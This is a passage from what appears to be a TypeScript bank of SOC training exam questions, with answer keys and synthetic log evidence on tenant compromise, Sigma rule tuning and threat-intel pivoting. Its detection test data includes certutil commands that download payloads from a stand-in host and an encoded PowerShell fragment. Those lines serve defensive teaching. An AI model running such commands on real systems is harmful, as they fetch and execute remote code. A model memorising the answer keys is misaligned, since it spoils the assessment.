      'Indeterminate sign-in cluster: wait one full week collecting endpoint logs before distinguishing spray from user lockouts.',
    ],
    answer: 0,
    explain: 'Failure distribution separates attacks from typos: 40 failures across 40 *distinct* users from one IP (203.0.113.24) is password spraying; a forgotten password fails repeatedly on *one* account. The subsequent 03:00 MFA-less PowerShell SDK success on a cloud-admin role makes this P1 active compromise regardless of endpoint logs.',
    caseFile: {
      scenario: 'The "high failure rate" alert fired at 03:05 on the tenant sign-in log.',
      artifacts: [
        {
          label: 'Sign-in failures then success (synthetic training data)',
          kind: 'entra',
          content: [
            '02:58–03:00  40 × sign-in failed  40 distinct users  source: 203.0.113.24',
            '            failure reason: invalid credentials (no MFA challenge reached)',
            '03:00:41  sign-in SUCCESS  user: d.baranov (cloud-admin role)',
            '          source: 203.0.113.24  client: PowerShell SDK  MFA: none (allow-listed IP?)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Tenant Compromise',
    q: 'M365 audit shows a transport rule silently BCC-ing all inbound mail to an external address, created at 23:47 by a global admin. What is the correct reading and response order?',
    options: [
      'Routine messaging rule typo from off-hours maintenance; file a low-priority ticket for Exchange admins to review tomorrow.',
      'Scheduled monthly compliance DLP validation run; confirm with legal compliance stakeholders and close out with no escalation.',
      'BEC exfil rule + compromised Global Admin: preserve rule/logs, remove rule, then revoke sessions and audit admin identity.',
      'Unregistered vendor mail-archive integration; verify third-party contract records and close if the recipient looks familiar.',
    ],
    answer: 2,
    explain: 'Silent external BCC transport rules paired with an inbox rule hiding "security" emails are textbook BEC persistence. Because a Global Admin created it at 23:47 with no change ticket, assume full admin identity compromise: preserve evidence first, disable/remove the malicious rules, then immediately revoke admin sessions, rotate credentials, and audit every action the account took.',
    caseFile: {
      scenario: 'The weekly mail-flow config diff shows a rule nobody remembers approving.',
      artifacts: [
        {
          label: 'M365 audit log (synthetic training data)',
          kind: 'm365',
          content: [
            '23:47:12  New-TransportRule  Name: "Compliance-Archive"',
            '          Mode: Silent  BlindCopyTo: archive-77@mail-arch.io (external)',
            '          Scope: all inbound messages',
            '          CreatedBy: g.tanaka (global admin)  ticket reference: none',
            '23:52  same actor: Add-InboxRule for g.tanaka — delete "security" subject mails',
          ].join('\n'),
        },
      ],
    },
  },
]

const INV_CLOUD_L3X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Tenant Compromise',
    q: 'CloudTrail shows AssumeRole chains where a developer\u2019s role assumed a deployment role that assumed a LOGS-READ role — from a laptop in the coffee shop range. What is the correct advanced reading?',
    options: [
      'Standard CI/CD deployment flow: role chaining across environments commonly executes from developer laptops over Wi-Fi IPs.',
      'Routine nightly backup execution: sequential AssumeRole hops reflect standard automated cross-account archival replication.',
      'Trust-policy privesc: dev→deploy→logs-read from a coffee-shop ASN indicates hijacked chain; audit trust-policy edits first.',
      'Unattributable CloudTrail chain: IAM role chaining erases actor history completely, requiring full packet capture to triage.',
    ],
    answer: 2,
    explain: 'Trust-policy tampering masquerades as normal role usage. The smoking guns are the privilege boundary crossing (`deploy-role` trust edited 3 days ago to reach `logs-read`), 47 log-discovery API calls, and a non-CI coffee-shop ASN source IP. Investigate who modified the trust policy and rotate compromised credentials/sessions.',
    caseFile: {
      scenario: 'The cloud posture review flagged "unusual role chaining" from an unmanaged source IP.',
      artifacts: [
        {
          label: 'CloudTrail excerpt (synthetic training data)',
          kind: 'cloudtrail',
          content: [
            '14:02:11  AssumeRole  src: dev-role  → deploy-role  IP 198.51.100.77',
            '14:02:14  AssumeRole  src: deploy-role → logs-read   IP 198.51.100.77',
            '14:02:40  ListBuckets + GetBucketPolicy (logs-read) × 47 calls',
            'trust history: deploy-role trust policy edited 3 days ago — added logs-read principal',
            'IP: 198.51.100.77 in coffee-shop ASN · all prior role usage: from CI runner (10.20.4.9)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Cloud Sign-in Evidence',
    q: 'The evidence shows an AiTM proxy (real login page, real MFA, session cookie stolen). Which defensive layer actually stops the NEXT one, given what the logs reveal?',
    options: [
      'Enforce URL-inspection user training so employees visually spot lookalike proxy domains before entering username/password.',
      'Adopt device-bound Token Protection, FIDO2 phishing-resistant MFA, and CAE session controls so relayed cookies cannot replay.',
      'Require 16-character passwords rotated every 30 days to shorten the exposure window after credentials cross an AiTM proxy.',
      'Keep legacy push MFA approvals intact and simply lengthen Conditional Access sign-in frequency timeouts to thirty days.',
    ],
    answer: 1,
    explain: 'Push MFA works right *through* an AiTM proxy—the user approves the genuine prompt while the attacker steals the resulting session cookie. Two controls break AiTM directly: **phishing-resistant FIDO2/passkey MFA** (origin-bound, refuses the proxy domain) and **session-bound defenses** (Token Protection binding tokens to managed devices + Continuous Access Evaluation). Password rotation leaves stolen cookies alive.',
    caseFile: {
      scenario: 'The tenant suffered an AiTM attack last week; you are writing the control recommendation with the log evidence.',
      artifacts: [
        {
          label: 'Sign-in log for the AiTM session (synthetic training data)',
          kind: 'entra',
          content: [
            '11:04  login OK  user: m.adeyemi  MFA: satisfied (push, user-approved)',
            '       client IP: 91.219.238.4 (proxy ASN)  device: unrecognized',
            '       note: MFA was genuine — user approved at the real page (relayed)',
            '11:06  same session token used from 91.219.238.4 → mail access (OAuth)',
            '       session cookie replayed from a second context 11:06–14:30 (beacon-like)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Hybrid Attack Paths',
    q: 'The evidence shows a service principal with a 730-day certificate credential, and audit shows federation-configuration WRITE on a tenant. Which attack is in progress, and what is the crown-jewel risk?',
    options: [
      'Routine certificate hygiene lapse: a 730-day SPN certificate violates 90-day policy but poses zero active takeover exposure.',
      'Planned ADFS-to-cloud migration cutover: off-hours federation issuer changes occur commonly without change-ticket tracking.',
      'Localized insider recon: the service principal reads federation metadata solely to map tenant configuration before exit.',
      'Golden SAML/federation backdoor: SPN cert + issuer overwrite lets attackers forge tokens for any user; rebuild trust keys.',
    ],
    answer: 3,
    explain: 'Pairing an unauthorized 730-day service principal certificate with a federation issuer overwrite (via Graph `Update-MgDomainFederationConfiguration`, replacing the retired MSOnline `Set-MsolDomainFederationSettings`) is the classic Golden SAML/federation backdoor—allowing attackers to forge valid tokens for any federated identity across the hybrid estate. Audit every trust setting, rotate signing keys, and revoke all suspicious sessions and SPN certs.',
    caseFile: {
      scenario: 'The monthly SPN-credential audit found a 730-day cert nobody requested; the federation config audit shows a matching write.',
      artifacts: [
        {
          label: 'Audit events (synthetic training data)',
          kind: 'entra',
          content: [
            'SPN "backup-sync-v2"  credential: cert, validity 730d, created 02:14 by g.tanaka',
            '        prior credential rotation policy: 90d · creation had no ticket',
            '02:15  Update-MgDomainFederationConfiguration called by same actor (via SPN)',
            '        federation config write: issuer URI changed to attacker-controlled value',
            '        impact: token signature validation now attacker-influenced',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Cloud Sign-in Evidence',
    q: 'An M365 user\u2019s sign-in shows "device code" flow completed in 9 seconds. What does the timing prove, and what is the correct conclusion about the user\u2019s role?',
    options: [
      'Device-code phishing: 9s completion + unmanaged IP + fake "printer setup" lure points to automated polling grabbing consent.',
      'Benign fast typing: experienced office users routinely open browsers and enter device codes cleanly inside nine seconds.',
      'Cached password replay: a 9-second device-code grant confirms stolen static credentials bypassed interactive user approval.',
      'Corrupt Entra timestamp artifact: device-code log events lack reliable start/stop clocks, so discard the 9-second delta.',
    ],
    answer: 0,
    explain: 'While a fast user with the login tab pre-opened could theoretically enter a code quickly, combining 9-second completion with an unmanaged device, external IP `203.0.113.24`, `offline_access` mail scopes, and the user reporting a bogus "printer setup" prompt confirms device-code phishing—where the attacker polls the token endpoint continuously to capture the token the instant the victim approves.',
    caseFile: {
      scenario: 'The tenant\u2019s sign-in anomaly rule fired on an M365 account: device-code flow, suspicious timing.',
      artifacts: [
        {
          label: 'Sign-in log (synthetic training data)',
          kind: 'entra',
          content: [
            '15:41:02  device code issued  user: m.adeyemi  flow: device-code',
            '15:41:11  token granted  user: m.adeyemi  device: unmanaged  IP: 203.0.113.24',
            'inter-event: 9 seconds  · scopes: Mail.Read, offline_access',
            'context: user reported approving "a printer setup prompt" at ~15:40',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Tenant Compromise',
    q: 'K8s audit shows a new cluster-role binding granting a pod identity cluster-admin, created by a CI service account at 03:14. What is the correct reading and the response\u2019s critical first step?',
    options: [
      'Normal GitOps escalation: CI runner accounts routinely mint undocumented cluster-admin bindings during overnight deployments.',
      'CI/CD supply-chain compromise: preserve binding, CI logs, and recent images first BEFORE revoking the compromised SA token.',
      'Unreliable K8s audit log: RBAC authorization mutations require kube-proxy debug logs before initiating any security triage.',
      'Harmless temporary developer test: revoke the binding immediately and skip inspecting images built over the past 48 hours.',
    ],
    answer: 1,
    explain: 'A CI service account minting an undocumented `cluster-admin` binding at 03:14—after building an image with an unexplained layer—signals CI/CD supply-chain compromise. Preserve evidence *first* (binding YAML, CI build logs, image digests/layers built over the last 48h) before loud revocation alerts the attacker; then rotate CI credentials and scan/quarantine suspect images so persistence cannot survive reset.',
    caseFile: {
      scenario: 'The K8s audit rule "new cluster-admin binding" fired at 03:14; the actor is the CI runner\u2019s service account.',
      artifacts: [
        {
          label: 'K8s audit log (synthetic training data)',
          kind: 'other',
          content: [
            '03:14:07  ClusterRoleBinding "ci-cd-admin" created  subject: pod-identity "default/app3"',
            '          role: cluster-admin  createdBy: system:serviceaccount:ci:deploy-bot',
            'context: deploy-bot built 2 images in the 48h prior; one has an unexplained layer',
            '          no GitOps record of any manifest requesting this binding',
          ].join('\n'),
        },
      ],
    },
  },
]

// ---------------- DET-401 @ L2/L3 (+5 each) ----------------

const INV_DET_L2X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Sigma Review',
    q: 'Review this Sigma rule: process_creation events for living-off-the-land. The golden dataset says it misses 2 of 5 technique variants. What is the defect, and which fix preserves the rule\u2019s intent?',
    options: [
      'The rule is overly broad as written; narrow selection to exact full command lines and accept the two missed variants safely.',
      'Single-dialect matching: cover all certutil abuse switches (-urlcache, -verifyctl, -decode) to capture the full surface.',
      'Windows platform logsource mismatch: add an explicit product filter so Sigma backends stop dropping non-urlcache variants.',
      'Defective golden test dataset: real captures vary unexpectedly, so relabel the two missed variants out of scope for review.',
    ],
    answer: 1,
    explain: 'When a LOLBin rule misses golden-set variants, the cause is almost always single-dialect matching — certutil supports `-urlcache`, `-verifyctl`, and `-decode` for download/decode abuse. Add each abuse switch family to the selection (`CommandLine|contains: [...]`) rather than widening to every benign certutil call or narrowing further. Never relabel valid test variants just to turn CI green.',
    caseFile: {
      scenario: 'Pre-promotion review: the golden dataset reports 2 of 5 certutil abuse variants unmatched by the Sigma rule.',
      artifacts: [
        {
          label: 'The Sigma rule (synthetic training data)',
          kind: 'rule',
          content: [
            'title: Certutil Download Abuse',
            'detection:',
            '  selection:',
            '    Image|endswith: \'certutil.exe\'',
            '    CommandLine|contains: \'-urlcache\'',
            '  condition: selection',
          ].join('\n'),
        },
        {
          label: 'Golden-set results (synthetic training data)',
          kind: 'other',
          content: [
            'variant 1 (match)    certutil -urlcache -f http://x/p.exe   ✓ fired',
            'variant 2 (miss)     certutil -verifyctl -f http://x/s.txt  ✗ not fired',
            'variant 3 (miss)     certutil -decode file.b64 out.exe      ✗ not fired',
            'variant 4 (match)    certutil -urlcache http://x/i.png      ✓ fired',
            'variant 5 (match)    certutil -urlcache -split -f http://x/a ✓ fired',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Tuning Decisions',
    q: 'A rule fires 1,200×/day for 3 days; per-source analytics show 1,190 of them come from two print servers\u2019 spooler service accounts. What is the correct tuning action?',
    options: [
      'Raise the alert threshold to >=5 events per 5 minutes so single-fire print-server noise clears across all enterprise hosts.',
      'Add a scoped rule exclusion for the two print servers\u2019 signed spooler-cli activity, preserving single-hit alerting elsewhere.',
      'Delete the detection rule completely, because 1,204 fires per day proves the underlying spooler behavior lacks signal value.',
      'Suppress alerts exclusively during business hours when print servers peak, leaving overnight detection scheduling enabled.',
    ],
    answer: 1,
    explain: 'When false positives concentrate overwhelmingly in one characterized benign class (two print servers running signed `spoolsv.exe -> spooler-cli.exe`), write a surgical, documented exclusion scoped to that host/process pair. Raising the threshold to >=5 drops genuine single-event LOLBin abuse everywhere, and business-hours suppression creates predictable daytime blind spots.',
    caseFile: {
      scenario: 'Rule "suspicious spool child process" is flooding the queue. You pulled per-source analytics before deciding.',
      artifacts: [
        {
          label: 'Firing analytics, 3 days (synthetic training data)',
          kind: 'other',
          content: [
            'total fires: 3,617  (1,204/day)',
            'per source: print-srv-01 spoolsv→spooler-cli  1,796',
            '            print-srv-02 spoolsv→spooler-cli  1,197',
            '            other hosts (23 fires)             23   ← distinct pattern',
            'parent/child: spoolsv.exe → "spooler-cli.exe" (signed print component)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Rule Review',
    q: 'The rule below uses a parent-image check to find script-host abuse. The pipeline reports a 40% parse-failure rate on CommandLine fields for these events. What is the correct engineering conclusion?',
    options: [
      'Ship the rule unchanged: CommandLine parse failures impact reporting dashboards only while parent-image logic still alerts.',
      'Escalate all 40% failed events as hostile defense impairment: attackers corrupt CommandLine lengths to blind SIEM parsers.',
      'Rewrite every corporate detection rule to inspect Image paths alone, because CommandLine fields cannot be parsed reliably.',
      'Silent 40% recall ceiling: unparsed CommandLine drops selection matches; fix parser truncation before trusting rule output.',
    ],
    answer: 3,
    explain: 'Field-level parse failure on an AND-ed selection field silently kills recall—missing fields evaluate false and generate zero alerts or errors. Fix the parser truncation upstream first (or fall back to reliable telemetry), because tuning thresholds cannot recover dropped fields. Pipeline bugs should not be assumed to be attacker evasion without evidence.',
    caseFile: {
      scenario: 'Post-deploy monitoring flagged the parse-failure rate on the rule\u2019s feed. The engineer must decide what it means.',
      artifacts: [
        {
          label: 'Pipeline health + rule (synthetic training data)',
          kind: 'rule',
          content: [
            'rule: script_host_abuse  selection: ParentImage|endswith: winword.exe AND CommandLine|contains \'-enc\'',
            'pipeline: winevent.process_creation  parse failures: 40% on CommandLine (length truncation)',
            'impact: events with unparseable CommandLine → field absent → selection false → not fired',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Efficacy Testing',
    q: 'A purple-team injection test exercises the exact technique a rule covers. The rule did not fire, but the events exist in the SIEM. Which triage step comes first?',
    options: [
      'Diff rule selection directly against actual SIEM test fields (catching the powershell.exe vs _ise and -e vs -enc mismatch).',
      'Rewrite the entire Sigma rule from scratch immediately, since missing any single purple-team exercise proves broken logic.',
      'Blame SIEM indexing latency and rerun the exact test untouched; delayed events usually miss the scheduled search window.',
      'Reject the purple-team test result first and verify payload execution before inspecting rule selection or SIEM fields.',
    ],
    answer: 0,
    explain: 'When events arrived cleanly in the SIEM but no alert fired, diff the rule selection against the exact event fields first—here it immediately exposes two dialect mismatches (`powershell_ise.exe` vs `powershell.exe`, and `-enc` vs `-e`). Rewriting blind risks duplicating the gap, latency does not explain fully indexed events, and confirming execution is already proven by the arriving logs.',
    caseFile: {
      scenario: 'Purple team ran T1059.001 exactly as the rule\u2019s technique coverage claims. Events landed in the SIEM; no alert.',
      artifacts: [
        {
          label: 'Test events vs rule (synthetic training data)',
          kind: 'other',
          content: [
            'rule selection: Image == powershell_ise.exe  AND CommandLine contains \'-enc\'',
            'test events:   Image == powershell.exe  (full console, not ISE)',
            '               CommandLine: "-e SQBFAFgA..."  (short alias, not \'-enc\')',
            'result: events in SIEM: YES (both fields normalized)  rule fired: NO',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Coverage Gaps',
    q: 'The coverage matrix shows T1003.003 (OS Credential Dumping: NTDS) uncovered, but raw file-access events are extremely noisy in testing. Which engineering decision is correct?',
    options: [
      'Accept the coverage gap permanently: high raw event noise proves NTDS dumping cannot be detected reliably in production.',
      'Enable the raw single-event rule anyway and let Tier 1 absorb 8,000 alerts/hour to turn the matrix coverage cell green.',
      'Correlate NTDS access with initiator context (unsigned binary, off-hours, unusual parent) instead of a noisy raw match.',
      'Defer all coverage work indefinitely until commercial SIEM vendors publish a zero-false-positive rule for T1003.003.',
    ],
    answer: 2,
    explain: 'Raw `ntds.dit` read volume is dominated by signed system tools (backup, AV, indexer) during business hours. That is a *design* constraint, not infeasibility—pair file access with initiator context (unsigned process, anomalous parent, off-hours, or `vssadmin`/`ntdsutil` creation) to catch T1003.003 cleanly with low noise rather than abandoning coverage or flooding the floor.',
    caseFile: {
      scenario: 'Coverage review: T1003.003 red for 2 quarters; testing the raw event shows 8,000 events/hour benign.',
      artifacts: [
        {
          label: 'Coverage + noise data (synthetic training data)',
          kind: 'other',
          content: [
            'T1003.003 (OS Credential Dumping: NTDS / ntds.dit) — rules: 0 · last exercised: never',
            'raw event rate in test: 8,000/hour, ~99% from: backup.exe, AVScanner.exe, index.exe',
            'benign initiators all: signed, system-path, business-hours',
            'test malicious sample: 4 events/hour, unsigned binary, 02:00–04:00, user-profile parent',
          ].join('\n'),
        },
      ],
    },
  },
]

const INV_DET_L3X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Sigma Review',
    q: 'Reviewing a detection-as-code repo: the CI validated the rule against a golden dataset, yet production shows the rule firing only 4×/day while the technique\u2019s exercise tests land 40×/week. What is the correct senior review conclusion?',
    options: [
      'The rule looks healthy as deployed, because four daily production fires represent an ideal tuned alert cadence for Tier 1.',
      'Validation/production skew: golden data uses `process_name` while prod maps `proc_name`; rebuild golden sets from prod logs.',
      'Purple-team test traffic is misconfigured, because 38 weekly exercise landings exceed realistic enterprise threat volumes.',
      'Downstream alert deduplication is swallowing hits; raise rule severity to Critical so deduplication stops grouping events.',
    ],
    answer: 1,
    explain: 'CI-green proves only that the rule matched the *test fixtures*, not production. Here the golden dataset used vendor casing/names (`process_name`) while the production pipeline renamed it (`proc_name`)—silently dropping alerts. Generate CI golden fixtures from production-normalized schemas so field-mapping drift fails builds before deploy.',
    caseFile: {
      scenario: 'The weekly efficacy review: rule "shim-db abuse" is CI-green, production-quiet, while purple exercises of the same technique land weekly.',
      artifacts: [
        {
          label: 'Efficacy data (synthetic training data)',
          kind: 'other',
          content: [
            'rule "appinit-shim-abuse": CI golden-set match 100% · production fires 4/day',
            'purple exercises (T1546.011 Application Shimming): 38 landings this week, all in SIEM',
            'golden dataset: generated from vendor samples, fields in vendor casing (process_name)',
            'production normalization: lowercase snake_case (process_name → proc_name mapping drift)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Tuning Decisions',
    q: 'A rule\u2019s FP profile: 90% of false positives come from ONE automation tool\u2019s nightly sweep, and the tool is migrating to signed binaries next quarter. What is the correct senior tuning decision?',
    options: [
      'Exclude the tool filename permanently and trust project managers to manually remove the suppression after rollout ships.',
      'Exclude strictly the current unsigned binary hash with a forced expiry/review date tied to next quarter\u2019s signed rollout.',
      'Suppress the entire detection rule overnight during the nightly sweep window so automation stops triggering queue noise.',
      'Keep all 191 daily false positives firing untouched, because any rule exclusion carries higher risk than analyst fatigue.',
    ],
    answer: 1,
    explain: 'Exclusions are time-bounded risk debt. Pinning to the current unsigned binary hash (not a broad process name that lets hijacked replacements hide) AND attaching an explicit expiry date forces re-validation when next quarter\'s signed migration arrives—preventing stale exclusions from hardening into permanent blind spots. Nightly rule suppression blinds the SOC during prime intrusion hours.',
    caseFile: {
      scenario: 'The tuning backlog item: rule "untrusted binary from user-writable path" — one automation tool accounts for 90% of its FPs.',
      artifacts: [
        {
          label: 'FP analytics + context (synthetic training data)',
          kind: 'other',
          content: [
            'rule "untrusted-binary-user-path": fires 210/day · FP rate 91%',
            'FP population: 191 fires = automation tool "assetinv.exe" (unsigned, from C:\\Tools)',
            'roadmap: assetinv migrating to signed binaries — next quarter (vendor confirmed)',
            'history: this tool\u2019s exclusions have previously outlived two prior tool migrations',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Coverage Gaps',
    q: 'The platform\u2019s best data source for a critical technique family (memory access patterns) is ETW, which the fleet does not collect. A vendor offers a turnkey collector. Which is the correct senior engineering decision path?',
    options: [
      'Procure and deploy fleet-wide immediately: turning a red matrix cell green in week one outweighs triage-load forecasting.',
      'Exclude memory-access techniques from coverage scoring, since ETW collection belongs purely to endpoint IT engineering.',
      'Build a custom kernel ETW pipeline in-house first, because internally authored collectors always outperform vendor tools.',
      'Run a 4-week, single-BU pilot measuring FP rate and daily analyst minutes before committing to fleet rollout at 74% load.',
    ],
    answer: 3,
    explain: 'Adding telemetry generates *work*, not just coverage. With the SOC already at 74% utilization, fleet-wide rollout of 40 new ETW rules blind risks collapsing the queue. A bounded 4-week pilot in one business unit measures real FP rate, storage cost, and analyst-minutes/day so leadership commits with operational proof—not vendor slideware.',
    caseFile: {
      scenario: 'Coverage review: the memory-access technique family is red; the vendor pitch promises one-week closure.',
      artifacts: [
        {
          label: 'Decision context (synthetic training data)',
          kind: 'other',
          content: [
            'gap: T1003 family (memory access patterns) — requires ETW providers, fleet: not collected',
            'vendor: turnkey ETW collector + 40 rules, "week-one closure"',
            'SOC capacity: 6 analysts, current alert load 74% utilization',
            'pilot option available: single business unit, 4 weeks, measurable',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Efficacy Testing',
    q: 'The rule claims T1055 coverage. The purple team\u2019s injection uses a novel injection method within T1055 and the rule stays silent. What is the correct senior conclusion about the coverage claim?',
    options: [
      'Update matrix to sub-technique granularity: Sysmon EID 8 covers CreateRemoteThread only, leaving T1055.012 uncovered.',
      'Keep the parent T1055 cell green as claimed: any single injection rule justifies marking the entire parent family covered.',
      'Invalidate the purple-team test result: process hollowing (T1055.012) falls outside generic T1055 coverage verification.',
      'Retire the existing Sysmon EID 8 rule immediately, since failing to detect hollowing proves the detection has no value.',
    ],
    answer: 0,
    explain: 'T1055 sub-techniques emit completely different telemetry: Sysmon EID 8 (`CreateRemoteThread`) detects classic remote-thread injection (used in `.001`/`.002` DLL/PE injection), NOT process hollowing (`T1055.012`) or APC injection (`T1055.004`). Keep the valuable EID 8 rule, and downgrade the matrix cell to sub-technique precision ("CreateRemoteThread covered / family partial") so leadership never mistakes one method for total coverage.',
    caseFile: {
      scenario: 'The quarterly coverage-honesty review: the matrix shows T1055 green; the injection test used process hollowing (T1055.012) and nothing fired.',
      artifacts: [
        {
          label: 'Coverage vs test data (synthetic training data)',
          kind: 'other',
          content: [
            'matrix: T1055 (process injection) — covered (green)',
            'rule inventory for the cell: 1 rule, selection: Sysmon EID 8 (CreateRemoteThread)',
            'purple test: T1055.012 process hollowing — landed clean, events present, rule silent',
            'sub-techniques under T1055: .001-.015 — EID 8 misses hollowing (.012) & APC (.004)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Rule Review',
    q: 'A data-engineering review finds that 3 of a rule\u2019s 5 selection fields are populated by only 40% of the pipeline\u2019s events. What is the correct conclusion and the right engineering action?',
    options: [
      'Leave the rule unchanged: partial field population is expected across mixed fleets and causes negligible recall reduction.',
      'Convert every AND condition directly to OR logic so the rule fires even when agent versions omit optional enrichment data.',
      'AND-ed logic caps recall at 40%: upgrade agents < v4.2 to fix missing fields, or add tiered fallback logic if delayed.',
      'Close the finding as a SIEM vendor bug and wait for an upstream platform patch without modifying rules or agent rollouts.',
    ],
    answer: 2,
    explain: 'In an AND-ed rule, effective recall cannot exceed the least-populated required field—here `IntegrityLevel` (40%) silently blinds the rule across 60% of endpoints running agents `< v4.2`. Upgrade the lagging agents first (fixing telemetry supply), and use tiered/branching logic rather than blindly flipping AND to OR (which floods the queue with false positives).',
    caseFile: {
      scenario: 'The platform\u2019s field-population audit flags a critical rule for review.',
      artifacts: [
        {
          label: 'Field population audit (synthetic training data)',
          kind: 'other',
          content: [
            'rule "proc_spawn_anomaly": 5 AND-ed fields',
            '  field population: Image 100% · ParentImage 100% · CommandLine 61%',
            '                    IntegrityLevel 40% · SigningEntity 41%',
            'effective recall ceiling: 40% of the events the rule targets',
            'cause analysis: IntegrityLevel/SigningEntity absent from agents < v4.2 (60% of fleet)',
          ].join('\n'),
        },
      ],
    },
  },
]

// ---------------- CTI-401 @ L2/L3 (+5 each) ----------------

const INV_CTI_L2X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Intel Pivoting',
    q: 'A report gives one phishing domain and the actor\u2019s last campaign ran 6 months ago. Which pivot path finds the CURRENT infrastructure, and why does it work?',
    options: [
      'Passive DNS lookups on loan-srv-verify.net alone, because historical A-record entries normally enumerate future live C2 hosts.',
      'Pivot on registration traits (registrar, nameserver pair, email pattern) into newly registered domains, then run passive DNS.',
      'Query sandbox repositories for identical malware hashes, assuming phishing kits without malware still reuse binary payloads.',
      'Rely exclusively on sector ISAC bulletins for active IOCs rather than pivoting from known infrastructure traits internally.',
    ],
    answer: 1,
    explain: 'Infrastructure rotates faster than operator habits: domains and IPs turn over rapidly, yet registrars, custom nameserver pairs (`ns1/ns2.dnsbox-pro.net`), and registrant email patterns often persist across quarters. Pivoting on those registration traits surfaces fresh staging domains before running passive DNS. Historical passive DNS looks backward, and this anchor explicitly notes no malware was used.',
    caseFile: {
      scenario: 'You have one intel anchor: phishing-domain "loan-srv-verify.net" from last quarter\u2019s campaign report.',
      artifacts: [
        {
          label: 'Anchor intelligence (synthetic training data)',
          kind: 'other',
          content: [
            'domain: loan-srv-verify.net  registered 214 days ago',
            '  registrar: nicreg-pro  ·  nameservers: ns1.dnsbox-pro.net, ns2.dnsbox-pro.net',
            '  registrant email pattern: jfoster + 4-digit string @privatemail (privacy-shielded)',
            'actor TTPs (last report): AiTM phishing, credential harvesting, no malware',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Campaign Analysis',
    q: 'Two intrusions, 8 months apart, share TTPs but not infrastructure. Which analytic conclusion is defensible, and what does the shared TTP set actually establish?',
    options: [
      'Confirmed identical operator: shared Evilginx TTPs establish direct attribution, and 8 months of new infra is guaranteed.',
      'Confirmed distinct operators: zero registrar, ASN, or cert overlap proves two separate crews acted totally independently.',
      'Inconclusive non-cluster: TTP overlap carries zero analytic value without direct IP or certificate overlap between events.',
      'Track as a provisional TTP cluster pending stronger links, because shared kits also spread across separate threat actors.',
    ],
    answer: 3,
    explain: 'Shared tradecraft warrants clustering for joint tracking, NOT naming a single operator—commercial or leaked kits like Evilginx are adopted by multiple crews. Conversely, zero infrastructure overlap does not prove distinct actors after an 8-month gap. Maintain a provisional cluster noting what artifacts (shared reg pattern, custom build, credential drop reuse) would promote or split it.',
    caseFile: {
      scenario: 'The sector ISAC asks whether the two intrusions your team saw belong to one actor.',
      artifacts: [
        {
          label: 'Intrusion comparison (synthetic training data)',
          kind: 'other',
          content: [
            'intrusion A (Q1): AiTM proxy, Evilginx-family kit, credential harvesting, no persistence',
            'intrusion B (Q3): AiTM proxy, Evilginx-family kit, credential harvesting, no persistence',
            'infrastructure overlap: none (distinct registrars, distinct ASN classes, distinct cert patterns)',
            'victims: A = payroll-adjacent staff, B = treasury-adjacent staff (same org type)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Feed Grading',
    q: 'A feed shows 99.9% "fire rate" on submitted indicators. What does that number actually measure, and what is the missing quality dimension?',
    options: [
      'True precision after disposition: 99.9% proves almost every indicator delivered by NetWatch-Elite catches confirmed threats.',
      'Self-confirming log hits (22% echoed internal logs, 8% true malicious); the missing metric is analyst-verified precision.',
      'Adversary coverage breadth: matching nearly all submitted indicators confirms alignment with your sector threat landscape.',
      'Delivery SLA latency: 99.9% reflects timely feed ingestion speed into the SIEM prior to active attacker C2 callbacks.',
    ],
    answer: 1,
    explain: 'Raw fire rate proves only log presence, NOT malice—especially when 22% of the feed echoes your own outbound logs and 61% of sampled fires are benign/sweep noise! True feed quality requires **closed-loop precision after analyst disposition** (confirmed malicious / all fires), which here is just 8%.',
    caseFile: {
      scenario: 'The annual feed-renewal decision needs a quality argument. The vendor slide shows 99.9% fire rate.',
      artifacts: [
        {
          label: 'Feed performance data (synthetic training data)',
          kind: 'other',
          content: [
            'feed "NetWatch-Elite": 12,400 indicators submitted to date',
            'fired: 12,387 (99.9%)  ·  fire types: endpoint-hash match 71%, network-ip 29%',
            'analyst dispositions of fires (sampled): malicious 8%, benign/sweep-noise 61%, unknown 31%',
            'indicator provenance: 22% of the feed\u2019s IPs first OBSERVED in our own outbound logs',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Operationalization',
    q: 'Intel reports a new AiTM kit. The detection asks: what is the correct operationalization for a domain-based feed when the kit rotates domains hourly?',
    options: [
      'Rely solely on the hourly domain blocklist: a 15-minute proxy sync window fully neutralizes 200 fresh rotating domains daily.',
      'Demand the actor registrar handle before taking any action, since durable controls cannot ship without WHOIS attribution.',
      'Shift to slower-decaying kit fingerprints, new-domain credential POST rules, and device-bound sessions; keep IOCs tactical.',
      'Delegate primary mitigation to URL-inspection user training so employees manually identify hourly rotating phishing hosts.',
    ],
    answer: 2,
    explain: 'Match control half-life to indicator decay: hourly-rotating domains outrun hourly IOC feeds. Operationalize the **durable** layers—stable login-clone template/asset fingerprints, behavioral detection of credential POSTs to newly registered domains, and FIDO2/device-bound session hardening—keeping the domain blocklist strictly as a tactical supplement.',
    caseFile: {
      scenario: 'The vendor report: the new kit rotates phishing domains hourly and harvests session cookies.',
      artifacts: [
        {
          label: 'Report extract (synthetic training data)',
          kind: 'other',
          content: [
            'kit "PhishFarm-v4": domain rotation ~1h, ~200 domains/day observed',
            '              template: bank-brand login clone, asset fingerprint stable v3→v4',
            '              harvest: session cookies + credentials, POST to rotating domain',
            'feed offers: hourly domain IOC list',
          ].join('\n'),
        },
      ],
    },
